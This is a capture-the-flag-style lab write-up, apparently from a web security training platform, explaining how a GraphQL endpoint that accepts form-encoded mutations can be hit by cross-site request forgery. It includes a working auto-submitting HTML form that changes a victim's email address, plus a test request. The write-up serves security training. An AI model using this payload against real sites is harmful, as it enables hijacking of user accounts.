# Lab: Performing CSRF exploits over GraphQL

- **Lab Name:** Performing CSRF exploits over GraphQL
- **Vulnerability Type:** GraphQL API — cross-site request forgery (CSRF) via form-encoded mutation
- **Difficulty:** Practitioner
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0a9000f10335e4a580203a6900290029.web-security-academy.net/
- **Exploit server:** https://exploit-0a6500c803eee4ce807b3980018d00ed.exploit-server.net/

## Solution

1. Login and email change on this lab are GraphQL mutations
   (`login` and `changeEmail(input: ChangeEmailInput{email: String!})`).
   The endpoint at `POST /graphql/v1` accepts `application/json` — but it
   also accepts `application/x-www-form-urlencoded` POSTs with the mutation
   in a `query` field. Verified on wiener's own session first:

   ```
   POST /graphql/v1  (Content-Type: application/x-www-form-urlencoded)
   query=mutation{changeEmail(input:{email:"test123@web-security-academy.net"}){email}}
   → {"data": {"changeEmail": {"email": "test123@web-security-academy.net"}}}
   ```

   (A `text/plain` body with the JSON as an input name was rejected:
   `400 "Query not present"` — only the urlencoded form works here.)
2. A plain HTML form can therefore send the mutation cross-site with no
   CORS preflight (simple form POST) and the victim's session cookie is
   attached automatically. Exploit page stored on the exploit server:

   ```html
   <html><body>
   <form action="https://0a9000f10335e4a580203a6900290029.web-security-academy.net/graphql/v1" method="POST">
   <input type="hidden" name="query" value='mutation{changeEmail(input:{email:"pwned@web-security-academy.net"}){email}}'>
   </form>
   <script>document.forms[0].submit();</script>
   </body></html>
   ```

3. Delivered to the victim via the exploit server ("Deliver exploit to
   victim"). The victim's browser submitted the form, changing the victim's
   email to `pwned@web-security-academy.net`. Solved after ~10 s of polling —
   "Congratulations, you solved the lab!" banner verified.

## Practical Explanation

The GraphQL endpoint treated a form-encoded POST as a valid API call, which
turned an ordinary CSRF form into a full API request. JSON-only endpoints are
protected by the CORS preflight (a cross-origin `application/json` POST needs
preflight approval), but `application/x-www-form-urlencoded` is a "simple"
request — no preflight, cookies included. That is exactly the gap the exploit
uses: the mutation rides inside a normal form submission.

## Lessons Learned

- If a GraphQL endpoint accepts anything other than `application/json`
  (form-encoded, GET with `?query=`), it is CSRF-able with a plain form —
  test every content type, not just JSON.
- Verify the encoding on your own session first (wiener) before delivering
  to the victim: `text/plain` failed here while urlencoded worked.
- Solver: `~/workspace/scripts/ps-gql.py` (Lab 5: store + deliver via the
  `ExploitServer` helper from `ps-csrf.py`, banner poll).
